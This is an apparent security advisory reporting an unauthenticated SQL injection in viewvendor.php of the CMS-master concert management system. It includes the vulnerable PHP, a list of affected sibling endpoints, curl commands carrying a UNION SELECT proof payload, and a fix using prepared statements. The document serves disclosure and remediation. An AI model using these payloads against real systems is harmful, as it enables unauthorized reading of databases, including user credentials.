# CMS-master (code-projects.org) — Unauthenticated SQL Injection in `viewvendor.php`

## Summary
`viewvendor.php` in **CMS-master** reads the `vendorid` GET parameter and
concatenates it directly into two SQL queries without parameterization,
escaping, or integer casting. An unauthenticated attacker can use a
`UNION SELECT` payload to read arbitrary data from the application's
database, including the `users` table (credentials and roles).

- **Vulnerability type:** SQL Injection (CWE-89)
- **Affected endpoint:** `GET /CMS-master/viewvendor.php?vendorid=<input>`
- **Vulnerable parameter:** `vendorid`
- **Authentication required:** None
- **CVSS 3.1:** 7.5 High — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

## Affected Product
- **Project:** CMS in PHP, CSS, JavaScript and MySQL ("Concert Management System", folder `CMS-master`)
- **Vendor / Source:** code-projects.org
- **Version:** 1.0

## Vulnerable Code
```php
$vid = $_GET["vendorid"];
$result4 = mysql_query("select * from vendor where vendor_id='$vid'");
$row = mysql_fetch_row($result4);
...
$result5 = mysql_query("select categoryid from vendor_category where vendorid='$vid'");
```
The `vendor` table has five columns, so a five-value `UNION SELECT` injects
an attacker-controlled row that the page renders directly in the Vendor
Details table.

**Sibling endpoints with the same root cause** (also unauthenticated):
`viewevent.php` (`eventid`), `viewassignedevents.php` (`concert`),
`managerapproval.php` (`concert`), `searchvendorresult.php` /
`searchvendorresult1.php` (`name`), `artistadded.php` (`id`), `imgup2.php`
(`id`), plus write handlers `eventupdated.php`, `vendorsuccess.php`,
`updatevendorinfo.php`.

## Steps to Reproduce

1. Confirm the endpoint with a normal vendor id:
   ```bash
   curl -i 'http://<target>/CMS-master/viewvendor.php?vendorid=1'
   ```
2. Send a UNION-based payload:
   ```bash
   curl -sS -G \
     --data-urlencode "vendorid=1' UNION SELECT 777,'SQLI_PROOF','1112223333','4445556666','999'-- -" \
     'http://<target>/CMS-master/viewvendor.php'
   ```
3. Observe the injected record in the HTTP 200 response:
   ```
   <tr><td>Name:</td><td>SQLI_PROOF</td></tr>
   <tr><td>Office Phone:</td><td>1112223333</td></tr>
   <tr><td>Cell Phone:</td><td>4445556666</td></tr>
   <tr><td>Money per Event:</td><td>999</td></tr>
   ```

A ready-to-run version is in [`poc.sh`](./poc.sh).

## Impact
An unauthenticated attacker can read arbitrary data from the application's
database. A `UNION SELECT` can retrieve columns from other tables, including
`users` (credentials and roles), enabling credential theft and further
compromise. The endpoint is read-only, so impact is high confidentiality
with no direct integrity or availability impact.

## Suggested Fix
Replace all dynamically concatenated SQL with parameterized queries /
prepared statements, and cast numeric identifiers to integers before use:

```php
$stmt = $pdo->prepare('SELECT vendor_id, name, office_phone, cell_phone,
                              money_per_event FROM vendor WHERE vendor_id = :id');
$stmt->execute([':id' => (int)$_GET['vendorid']]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
```
Also use a least-privilege database account and remediate all sibling
endpoints listed above, which share the same root cause.

## Disclosure
Identified and validated through an authorized security assessment on a
private test deployment. Reported for CVE assignment; no production systems
were accessed.
